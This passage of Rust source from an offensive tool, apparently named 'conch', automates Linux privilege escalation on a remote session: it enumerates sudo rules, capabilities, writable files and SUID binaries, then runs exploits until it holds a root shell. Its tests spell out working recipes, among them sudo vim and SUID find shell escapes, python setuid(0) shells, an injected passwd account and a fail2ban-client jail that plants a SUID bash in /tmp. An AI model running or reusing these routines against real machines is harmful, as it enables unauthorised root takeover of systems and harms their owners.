        session_root: false,
        root_tty: false,
        user_before,
        method: None,
        attempts,
        notes,
    })
}

/// Checks that are cheap and cover every plan vector except SUID: sudo rules, capabilities,
/// writable files/dirs and group membership (docker). `conch root` runs these first; the
/// filesystem-wide SUID/SGID scan (phase 2) only runs when they did not produce root.
const FAST_CHECKS: [&str; 4] = ["identity", "sudo", "capabilities", "writable"];

/// Autonomous escalation: check whether the session is already root, then get root by the
/// fastest route available.
///
/// Phase 1 runs only the cheap plan checks (sudo rules, capabilities, writable files, groups)
/// and tries their exploits — sudo is usually instant. Only when phase 1 does not get root does
/// phase 2 run the slow SUID/SGID filesystem scan and try those candidates. The first candidate
/// that proves root wins and nothing else is tried; the full 13-check analysis is what
/// `conch analyze` is for.
pub async fn escalate(
    client: &ControlClient,
    session: &str,
    opts: &EscalateOptions,
) -> Result<Escalation, String> {
    opts.step("checking whether the session is already root");
    // Already root? (`id` prints uid=0(root) ...).
    if let Ok(run) = client.run(session, "id", Some(4_000)).await {
        if !run.timed_out && run.output.lines().any(|l| l.trim().starts_with("uid=0(")) {
            let mut notes = vec!["session is already uid 0 (root)".to_string()];
            // Already root — still give the shell the full-TTY treatment.
            opts.step("upgrading the root shell to a full TTY");
            let root_tty = ensure_root_tty(client, session, &mut notes).await;
            return Ok(Escalation {
                session: session.to_string(),
                generated_at: now_unix(),
                root: true,
                session_root: true,
                root_tty,
                user_before: "root".into(),
                method: None,
                attempts: Vec::new(),
                notes,
            });
        }
    }

    let on_step = opts
        .on_step
        .as_deref()
        .map(|cb| cb as &(dyn Fn(&str) + Send + Sync));

    // Phase 1 — cheap checks only (no filesystem-wide find).
    opts.step("phase 1/2 · checking sudo rules, capabilities, writable files");
    let fast_checks: Vec<String> = FAST_CHECKS.iter().map(|s| s.to_string()).collect();
    let mut report =
        privesc::enumerate_watched(client, session, Some(fast_checks), on_step).await?;
    let mut esc = run_plan(
        client,
        session,
        &report,
        opts,
        &[],
        Vec::new(),
        Vec::new(),
        false,
    )
    .await?;
    if esc.root {
        return Ok(esc);
    }
    let tried: Vec<String> = esc.attempts.iter().map(|a| a.command.clone()).collect();

    // Phase 2 — SUID/SGID scan, only because phase 1 did not get root.
    opts.step("phase 2/2 · scanning SUID/SGID binaries");
    let suid_report =
        privesc::enumerate_watched(client, session, Some(vec!["suid".into()]), on_step).await?;
    report.checks.extend(suid_report.checks);
    report.summary.suid_bins = suid_report.summary.suid_bins;
    report.summary.sgid_bins = suid_report.summary.sgid_bins;

    esc = run_plan(
        client,
        session,
        &report,
        opts,
        &tried,
        std::mem::take(&mut esc.attempts),
        std::mem::take(&mut esc.notes),
        true,
    )
    .await?;
    if esc.root {
        return Ok(esc);
    }

    // Cold/slow target fallback: a plan check timed out or every candidate timed out — run one
    // fresh full enumeration and retry the plan from the top.
    let all_timed_out =
        !esc.attempts.is_empty() && esc.attempts.iter().all(|a| a.status == "timeout");
    if report_is_incomplete(&report) || all_timed_out {
        opts.step("retrying with a fresh full enumeration");
        let full = privesc::enumerate_watched(client, session, None, on_step).await?;
        let retry = run_plan(
            client,
            session,
            &full,
            opts,
            &[],
            esc.attempts.clone(),
            esc.notes.clone(),
            true,
        )
        .await?;
        if retry.root || retry.attempts.len() >= esc.attempts.len() {
            esc = retry;
        }
    }
    Ok(esc)
}

/// Human-readable rendering of an escalation run for the CLI / MCP text content.
pub fn render_escalation_human(e: &Escalation) -> String {
    let mut out = String::new();
    if e.root {
        match &e.method {
            Some(m) => {
                out.push_str(&format!(
                    "ROOT on {} — {} [{}] in {} ms\n  command : {}\n  proof   : {}\n  session : {}\n",
                    e.session,
                    m.title,
                    m.vector,
                    m.duration_ms,
                    m.command,
                    if m.proof.is_empty() { "euid 0" } else { &m.proof },
                    if e.session_root {
                        if e.root_tty {
                            "interactive shell is now root (id -u = 0), full TTY (pty)"
                        } else {
                            "interactive shell is now root (id -u = 0) — not a TTY"
                        }
                    } else {
                        "root verified for the command; interactive shell not replaced"
                    }
                ));
            }
            None => out.push_str(&format!(
                "ROOT on {} — the session is already root (uid 0){}.\n",
                e.session,
                if e.root_tty { ", full TTY (pty)" } else { "" }
            )),
        }
    } else {
        out.push_str(&format!(
            "NOT ROOT on {} — {} candidate(s) executed, none produced euid 0.\n",
            e.session,
            e.attempts.len()
        ));
    }
    if !e.attempts.is_empty() {
        out.push_str("\nAttempts:\n");
        for a in &e.attempts {
            out.push_str(&format!(
                "  #{:<2} {:<8} {:<7} {:>5} ms  {:<12} {}\n",
                a.rank, a.status, a.vector, a.duration_ms, a.title, a.command
            ));
        }
    }
    if !e.notes.is_empty() {
        out.push_str("\nNotes:\n");
        for n in &e.notes {
            out.push_str(&format!("  - {n}\n"));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::privesc::{EnumReport, Summary};

    fn report_with(summary: Summary) -> EnumReport {
        EnumReport {
            session: "s1".into(),
            os: "unix".into(),
            generated_at: 0,
            checks: Vec::new(),
            summary,
        }
    }

    #[test]
    fn root_proof_parser_accepts_uid_euid_and_bare_zero() {
        assert!(is_root_output("uid=0(root) gid=0(root) groups=0(root)"));
        assert!(is_root_output(
            "uid=1000(bob) gid=1000(bob) euid=0(root) groups=1000(bob)"
        ));
        assert!(is_root_output("0\n"));
        assert!(is_root_output("noise\n0\nmore"));
        assert!(is_root_output("uid=0 gid=0 groups=0"));
        assert!(!is_root_output(
            "uid=1000(bob) gid=1000(bob) groups=1000(bob)"
        ));
        assert!(!is_root_output(
            "uid=1000(bob) gid=1000(bob) euid=1000(bob)"
        ));
        assert!(!is_root_output("sudo: a password is required"));
        assert!(!is_root_output(""));
    }

    #[test]
    fn proof_extraction_prefers_the_id_line() {
        assert_eq!(
            extract_proof("warning\nuid=0(root) gid=0(root) groups=0(root)\n"),
            "uid=0(root) gid=0(root) groups=0(root)"
        );
        assert_eq!(extract_proof("0\n"), "euid=0");
        assert_eq!(extract_proof("nothing"), "");
    }

    #[test]
    fn plan_covers_sudo_suid_caps_writable_in_order() {
        let s = Summary {
            user: "bob".into(),
            uid: "1000".into(),
            sudo_rules: vec!["(ALL) NOPASSWD: /usr/bin/vim".into()],
            suid_bins: vec!["/usr/bin/find".into(), "/usr/bin/pkexec".into()],
            cap_bins: vec!["/usr/bin/python3 cap_setuid=ep".into()],
            writable_files: vec!["/etc/passwd".into()],
            ..Default::default()
        };
        let plan = build_plan(&report_with(s));
        let vectors: Vec<&str> = plan.iter().map(|e| e.vector.as_str()).collect();
        assert_eq!(
            vectors,
            vec![
                "sudo",
                "sudo",
                "sudo",
                "sudo",
                "suid",
                "capabilities",
                "writable"
            ]
        );
        assert!(plan[0].verify.contains("sudo -n id"));
        let vim = plan.iter().find(|e| e.title.contains("vim")).unwrap();
        assert!(vim.verify.contains("-es -c ':!id'"));
        assert!(vim.rootify.as_deref().unwrap().contains(":!/bin/sh"));
        let find = plan.iter().find(|e| e.title == "SUID find").unwrap();
        assert!(find.verify.contains("-exec id"));
        assert!(find.rootify.as_deref().unwrap().contains("/bin/sh -p"));
        let py = plan.iter().find(|e| e.title.contains("python3")).unwrap();
        assert!(py.verify.contains("os.setuid(0)"));
        let pw = plan
            .iter()
            .find(|e| e.title.contains("/etc/passwd"))
            .unwrap();
        assert!(pw.verify.contains("conchpwn::0:0"));
        assert_eq!(
            pw.rootify.as_deref(),
            Some("su -s /bin/sh conchpwn 2>/dev/null || su conchpwn")
        );
    }

    #[test]
    fn plan_skips_password_sudo_rules_and_dedupes() {
        let s = Summary {
            sudo_rules: vec![
                "(ALL) /usr/bin/vim".into(),
                "(ALL) NOPASSWD: /usr/bin/vim".into(),
                "(ALL) NOPASSWD: /usr/bin/vim".into(),
            ],
            suid_bins: vec!["/usr/bin/find".into(), "/bin/find".into()],
            ..Default::default()
        };
        let plan = build_plan(&report_with(s));
        // 3 generic sudo probes + 1 vim recipe + 1 find recipe (the second find is the same
        // binary with the same verify command only if the path matches; /bin/find differs).
        let vim_count = plan
            .iter()
            .filter(|e| e.title == "sudo vim (NOPASSWD)")
            .count();
        assert_eq!(vim_count, 1);
        assert!(!plan
            .iter()
            .any(|e| e.title == "sudo vim" && !e.title.contains("NOPASSWD")));
    }

    #[test]
    fn plan_handles_all_rule_and_docker_group() {
        let s = Summary {
            sudo_rules: vec!["(ALL) NOPASSWD: ALL".into()],
            docker_group: true,
            writable_files: vec!["/etc/sudoers".into(), "/etc/sudoers.d/".into()],
            ..Default::default()
        };
        let plan = build_plan(&report_with(s));
        assert_eq!(plan.iter().filter(|e| e.vector == "sudo").count(), 3);
        assert!(plan
            .iter()
            .any(|e| e.title.contains("/etc/sudoers is writable")));
        assert!(plan
            .iter()
            .any(|e| e.title.contains("/etc/sudoers.d is writable")));
        assert!(plan.iter().any(|e| e.vector == "groups"));
    }

    #[test]
    fn full_root_recipes_drop_into_a_uid0_shell() {
        let s = Summary {
            suid_bins: vec![
                "/usr/bin/python2.7".into(),
                "/usr/bin/perl5.30".into(),
                "/usr/bin/ruby9.9".into(),
                "/usr/bin/php8.9".into(),
                "/usr/bin/bash".into(),
                "/usr/bin/find".into(),
            ],
            cap_bins: vec!["/usr/bin/python3.99 cap_setuid=ep".into()],
            ..Default::default()
        };
        let plan = build_plan(&report_with(s));
        let exploit = |title: &str| {
            plan.iter()
                .find(|e| e.title == title)
                .unwrap_or_else(|| panic!("missing exploit {title}"))
        };
        let py = exploit("SUID python2.7")
            .rootify
            .clone()
            .unwrap_or_default();
        assert!(py.contains("os.setgid(0);os.setuid(0)"), "{py}");
        assert!(py.contains("os.execl(\"/bin/sh\",\"sh\")"), "{py}");
        let perl = exploit("SUID perl5.30").rootify.clone().unwrap_or_default();
        assert!(perl.contains("$(=0; $)=0; $<=0; $>=0;"), "{perl}");
        let ruby = exploit("SUID ruby9.9").rootify.clone().unwrap_or_default();
        assert!(ruby.contains("/tmp/.conch-rb.rb"), "{ruby}");
        assert!(
            ruby.contains("Process::Sys.setgid(0);Process::Sys.setuid(0)"),
            "{ruby}"
        );
        let php = exploit("SUID php8.9");
        assert!(php.verify.contains("posix_geteuid"), "{}", php.verify);
        let php_root = php.rootify.clone().unwrap_or_default();
        assert!(
            php_root.contains("posix_setgid(0);posix_setuid(0)"),
            "{php_root}"
        );
        // cap_setuid has no CAP_SETGID: setuid(0) only (setgid(0) would fail with EPERM).
        let cap = exploit("cap_setuid on python3.99")
            .rootify
            .clone()
            .unwrap_or_default();
        assert!(cap.contains("os.setuid(0);os.system(\"/bin/sh\")"), "{cap}");
        assert!(!cap.contains("setgid"), "{cap}");
        // euid-root shells (bash -p, sh -p, find -exec ...) are normalised by REAL_ROOT_FIXES.
        assert!(REAL_ROOT_FIXES
            .iter()
            .any(|f| f.contains("os.setgid(0);os.setuid(0)")));
        assert!(REAL_ROOT_FIXES.iter().any(|f| f.starts_with("perl ")));
        assert!(REAL_ROOT_FIXES.iter().any(|f| f.starts_with("ruby ")));
        assert!(REAL_ROOT_FIXES
            .iter()
            .any(|f| f.contains("setpriv --reuid=0 --regid=0 --clear-groups /bin/sh")));
    }

    #[test]
    fn plan_covers_fail2ban_client_sudo_rule() {
        let s = Summary {
            sudo_rules: vec!["(ALL) NOPASSWD: /usr/bin/fail2ban-client".into()],
            ..Default::default()
        };
        let plan = build_plan(&report_with(s));
        let ex = plan
            .iter()
            .find(|e| e.title == "sudo fail2ban-client (NOPASSWD)")
            .unwrap_or_else(|| {
                panic!(
                    "missing fail2ban-client recipe: {:?}",
                    plan.iter().map(|e| &e.title).collect::<Vec<_>>()
                )
            });
        assert_eq!(ex.vector, "sudo");
        // Verify plants a jail whose actionstart writes `id` as root, restarts fail2ban with the
        // attacker config dir and reads the proof back.
        assert!(
            ex.verify.contains("fail2ban-client -c $d/ -v restart"),
            "{}",
            ex.verify
        );
        assert!(
            ex.verify.contains(
                "actionstart = /bin/sh -c \"rm -f /tmp/.conch-f2b-proof; id > /tmp/.conch-f2b-proof"
            ),
            "{}",
            ex.verify
        );
        assert!(
            ex.verify.contains("cat /tmp/.conch-f2b-proof"),
            "{}",
            ex.verify
        );
        assert!(
            ex.verify
                .contains("rm -f /tmp/.conch-f2b-proof 2>/dev/null"),
            "{}",
            ex.verify
        );
        // Rootify plants a SUID bash (or sh) via actionstart (atomic rename into place) and
        // execs it.
        let rootify = ex.rootify.clone().unwrap_or_default();
        assert!(
            rootify.contains(
                "chmod 4755 /tmp/.conch-rootsh.new; mv -f /tmp/.conch-rootsh.new /tmp/.conch-rootsh"
            ),
            "{rootify}"
        );
        assert!(rootify.contains("exec /tmp/.conch-rootsh -p"), "{rootify}");
        assert!(
            rootify.contains("sudo -n /usr/bin/fail2ban-client -c $d/ -v restart"),
            "{rootify}"
        );
        // The generic sudo probes are tried first; the per-rule recipe follows them.
        let idx = plan
            .iter()
            .position(|e| e.title == "sudo fail2ban-client (NOPASSWD)")
            .unwrap();
        assert!(idx >= 3, "generic sudo probes should come first: {idx}");
        assert!(plan[..idx]
            .iter()
            .all(|e| e.title.starts_with("sudo ") && e.title.contains("generic")));
    }

    /// Fake control API for escalation tests: canned outputs per command, records every command
    /// it saw, and flips the simulated session to euid-root / full-root when rootify commands run.
    async fn fake_escalation_server(
        sudo_all: bool,
        suid_find: bool,
    ) -> (
        String,
        std::sync::Arc<std::sync::Mutex<Vec<String>>>,
        tokio::task::JoinHandle<()>,
    ) {
        use crate::protocol::{ControlRequest, ControlResponse, RunResult};
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
        use tokio::net::TcpListener;
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        let seen: std::sync::Arc<std::sync::Mutex<Vec<String>>> = Default::default();
        let seen_task = seen.clone();
        let handle = tokio::spawn(async move {
            let mut full_root = false;
            let mut euid_root = false;
            loop {
                let Ok((stream, _)) = listener.accept().await else {
                    break;
                };
                let (rd, mut wr) = stream.into_split();
                let mut lines = BufReader::new(rd).lines();
                while let Ok(Some(line)) = lines.next_line().await {
                    let req: ControlRequest = match serde_json::from_str(&line) {
                        Ok(r) => r,
                        Err(_) => break,
                    };
                    let resp = match req {
                        ControlRequest::Run {
                            session, command, ..
                        } => {
                            seen_task
                                .lock()
                                .unwrap_or_else(|p| p.into_inner())
                                .push(command.clone());
                            let ok = |out: &str, timed_out: bool| {
                                ControlResponse::ok(
                                    serde_json::to_value(RunResult {
                                        session: session.clone(),
                                        command: command.clone(),
                                        output: out.to_string(),
                                        duration_ms: 1,
                                        timed_out,
                                    })
                                    .unwrap(),
                                )
                            };
                            let resp = if command == "id" {
                                if full_root {
                                    ok("uid=0(root) gid=0(root) groups=0(root)", false)
                                } else if euid_root {
                                    ok(
                                        "uid=1000(bob) gid=1000(bob) euid=0(root) groups=1000(bob)",
                                        false,
                                    )
                                } else {
                                    ok("uid=1000(bob) gid=1000(bob) groups=1000(bob)", false)
                                }
                            } else if command.contains("=== id ===") {
                                ok(
                                    "=== id ===\nuid=1000(bob) gid=1000(bob) groups=1000(bob)\n=== whoami ===\nbob\n=== groups ===\nbob\n",
                                    false,
                                )
                            } else if command.contains("=== sudo_version ===") {
                                let list = if sudo_all {
                                    "User bob may run the following commands:\n    (ALL) NOPASSWD: ALL\n"
                                } else {
                                    "sudo: a password is required\n"
                                };
                                ok(
                                    &format!(
                                        "=== sudo_version ===\nSudo version 1.9.9\n=== sudo_list ===\n{list}=== sudoers_d ===\n"
                                    ),
                                    false,
                                )
                            } else if command.contains("=== getcap ===") {
                                ok("=== getcap ===\n=== cap_self ===\n", false)
                            } else if command.contains("=== writable_etc ===") {
                                ok("=== writable_etc ===\n=== writable_dirs ===\n", false)
                            } else if command.contains("=== suid ===") {
                                if suid_find {
                                    ok("=== suid ===\n/usr/bin/find\n=== sgid ===\n", false)
                                } else {
                                    ok("=== suid ===\n=== sgid ===\n", false)
                                }
                            } else if command == "sudo -n id" {
                                if sudo_all {
                                    ok("uid=0(root) gid=0(root) groups=0(root)", false)
                                } else {
                                    ok("", false)
                                }
                            } else if command == "sudo -n /bin/sh" {
                                // The root shell replaces the session shell and never returns.
                                full_root = true;
                                ok("", true)
                            } else if command.contains("-exec id") {
                                ok(
                                    "uid=1000(bob) gid=1000(bob) euid=0(root) groups=1000(bob)",
                                    false,
                                )
                            } else if command.contains("-exec /bin/sh -p") {
                                // SUID find leaves an euid-root shell reading the session.
                                euid_root = true;
                                ok("", true)
                            } else if command
                                .starts_with("python3 -c 'import os;os.setgid(0);os.setuid(0)")
                            {
                                full_root = true;
                                ok("", true)
                            } else {
                                ok("", false)
                            };
                            resp
                        }
                        ControlRequest::Upgrade { .. } => ControlResponse::ok(
                            serde_json::json!({"tty": true, "upgraded": true, "shell": "pty"}),
                        ),
                        _ => ControlResponse::err("not needed"),
                    };
                    let mut out = serde_json::to_string(&resp).unwrap();
                    out.push('\n');
                    if wr.write_all(out.as_bytes()).await.is_err() {
                        break;
                    }
                }
            }
        });
        (addr, seen, handle)
    }

    #[tokio::test]
    async fn fast_path_tries_sudo_first_and_skips_the_suid_scan() {
        let (addr, seen, server) = fake_escalation_server(true, true).await;
        let client = crate::client::ControlClient::new(addr);
        let steps: std::sync::Arc<std::sync::Mutex<Vec<String>>> = Default::default();
        let steps_cb = steps.clone();
        let opts = EscalateOptions {
            on_step: Some(std::sync::Arc::new(move |label: &str| {
                steps_cb
                    .lock()
                    .unwrap_or_else(|p| p.into_inner())
                    .push(label.to_string())
            })),
            ..Default::default()
        };
        let esc = escalate(&client, "s1", &opts).await.unwrap();
        server.abort();
        assert!(esc.root && esc.session_root && esc.root_tty, "{esc:?}");
        assert_eq!(
            esc.method.as_ref().map(|m| m.title.as_str()),
            Some("sudo id (generic)")
        );
        assert_eq!(
            esc.attempts.len(),
            1,
            "must stop after the first working method: {:?}",
            esc.attempts
        );
        let cmds = seen.lock().unwrap_or_else(|p| p.into_inner()).clone();
        assert!(
            !cmds.iter().any(|c| c.contains("=== suid ===")),
            "SUID scan must not run when sudo already worked: {cmds:?}"
        );
        assert!(
            !cmds
                .iter()
                .any(|c| c.contains("=== uname ===") || c.contains("=== cron_listing ===")),
            "full-analysis checks must not run for conch root: {cmds:?}"
        );
        assert!(cmds.iter().any(|c| c.contains("=== sudo_version ===")));
        assert!(cmds.iter().any(|c| c == "sudo -n id"));
        assert!(cmds.iter().any(|c| c == "sudo -n /bin/sh"));
        // The progress hook saw each step (spinner labels).
        let steps = steps.lock().unwrap_or_else(|p| p.into_inner()).clone();
        assert!(
            steps.iter().any(|s| s.contains("trying sudo id (generic)")),
            "{steps:?}"
        );
        assert!(steps.iter().any(|s| s.contains("full TTY")), "{steps:?}");
        assert!(steps.iter().any(|s| s.contains("phase 1/2")), "{steps:?}");
        assert!(
            !steps.iter().any(|s| s.contains("phase 2/2")),
            "phase 2 label must not appear when phase 1 rooted: {steps:?}"
        );
    }

    #[tokio::test]
    async fn suid_only_target_is_rooted_in_phase_two_and_normalised() {
        let (addr, seen, server) = fake_escalation_server(false, true).await;
        let client = crate::client::ControlClient::new(addr);
        let opts = EscalateOptions::default();
        let esc = escalate(&client, "s1", &opts).await.unwrap();
        server.abort();
        assert!(esc.root && esc.session_root && esc.root_tty, "{esc:?}");
        assert_eq!(
            esc.method.as_ref().map(|m| m.title.as_str()),
            Some("SUID find")
        );
        let cmds = seen.lock().unwrap_or_else(|p| p.into_inner()).clone();
        assert!(cmds.iter().any(|c| c.contains("=== suid ===")));
        // Each phase ran its checks exactly once (no full re-enumeration on the happy path).
        assert_eq!(
            cmds.iter().filter(|c| c.contains("=== suid ===")).count(),
            1,
            "{cmds:?}"
        );
        assert_eq!(
            cmds.iter()
                .filter(|c| c.contains("=== sudo_version ==="))
                .count(),
            1,
            "{cmds:?}"
        );
        assert!(
            !cmds.iter().any(|c| c.contains("=== uname ===")),
            "full-analysis checks must not run for conch root: {cmds:?}"
        );
        // The euid-only shell was normalised to a real uid-0 shell.
        assert!(cmds
            .iter()
            .any(|c| c.starts_with("python3 -c 'import os;os.setgid(0);os.setuid(0)")));
    }

    #[test]
    fn empty_report_builds_empty_plan() {
        assert!(build_plan(&report_with(Summary::default())).is_empty());
    }

    #[test]
    fn human_render_mentions_root_and_attempts() {
        let e = Escalation {
            session: "s1".into(),
            generated_at: 0,
            root: true,
            session_root: true,
            root_tty: true,
            user_before: "bob".into(),
            method: Some(Attempt {
                rank: 2,
                vector: "sudo".into(),
                title: "sudo vim (NOPASSWD)".into(),
                command: "sudo -n /usr/bin/vim -es -c ':!id' -c ':q!'".into(),
                status: "root".into(),
                duration_ms: 12,
                proof: "uid=0(root) gid=0(root) groups=0(root)".into(),
            }),
            attempts: vec![],
            notes: vec![],
        };
        let text = render_escalation_human(&e);
        assert!(text.starts_with("ROOT on s1"));
        assert!(text.contains("sudo vim (NOPASSWD)"));
        assert!(text.contains("uid=0(root)"));
        assert!(text.contains("full TTY (pty)"), "{text}");

        // A root shell without a PTY is reported as such.
        let no_tty = Escalation {
            root_tty: false,
            ..e.clone()
        };
        let text = render_escalation_human(&no_tty);
        assert!(text.contains("not a TTY"), "{text}");
        // Already-root sessions mention the TTY state too.
        let already = Escalation {
            root_tty: true,
            method: None,
            ..e
        };
        let text = render_escalation_human(&already);
        assert!(
            text.contains("already root (uid 0), full TTY (pty)"),
            "{text}"
        );
    }

    fn check(id: &str, status: &str) -> crate::privesc::CheckResult {
        crate::privesc::CheckResult {
            id: id.into(),
            title: id.into(),
            status: status.into(),
            output: String::new(),
            duration_ms: 1,
        }
    }

    #[test]
    fn incomplete_reports_trigger_a_retry() {
        // A report whose SUID check timed out may be missing vectors: retry.
        let mut report = report_with(Summary {
            uid: "1000".into(),
            user: "bob".into(),
            ..Default::default()
        });
        report.checks = vec![check("identity", "ok"), check("suid", "timeout")];
        assert!(report_is_incomplete(&report));

        // A failed plan check counts as well (e.g. the session hiccuped mid-enumeration).
        report.checks = vec![check("identity", "ok"), check("sudo", "error")];
        assert!(report_is_incomplete(&report));

        // A clean report (even with nothing exploitable) is complete: no extra pass.
        report.checks = vec![
            check("identity", "ok"),
            check("sudo", "ok"),
            check("suid", "ok"),
            check("capabilities", "ok"),
            check("writable", "ok"),
        ];
        assert!(!report_is_incomplete(&report));

        // A timeout in a non-plan check (cron, network, ...) does not make the report incomplete.
        report.checks.push(check("cron", "timeout"));
        assert!(!report_is_incomplete(&report));

        // No identity (uid unknown) means the enumeration did not really run: retry.
        let mut anon = report_with(Summary::default());
        anon.checks = vec![check("identity", "ok")];
        assert!(report_is_incomplete(&anon));
    }

    #[test]
    fn retry_decision_only_for_failed_escalations() {
        let report = report_with(Summary {
            uid: "1000".into(),
            ..Default::default()
        });
        let esc = |root: bool, statuses: &[&str]| Escalation {
            session: "s1".into(),
            generated_at: 0,
            root,
            session_root: false,
            root_tty: false,
            user_before: "bob".into(),
            method: None,
            attempts: statuses
                .iter()
                .enumerate()
                .map(|(i, s)| Attempt {
                    rank: (i + 1) as u32,
                    vector: "suid".into(),
                    title: "SUID find".into(),
                    command: "find".into(),
                    status: (*s).into(),
                    duration_ms: 1,
                    proof: String::new(),
                })
                .collect(),
            notes: vec![],
        };
        assert!(!escalation_needs_retry(&esc(true, &["timeout"]), &report));
        // Every candidate timed out (cold/slow target): retry once.
        assert!(escalation_needs_retry(
            &esc(false, &["timeout", "timeout"]),
            &report
        ));
        // Candidates ran and simply failed: retrying would repeat the same work.
        assert!(!escalation_needs_retry(
            &esc(false, &["failed", "timeout"]),
            &report
        ));
        assert!(!escalation_needs_retry(&esc(false, &[]), &report));
    }
}
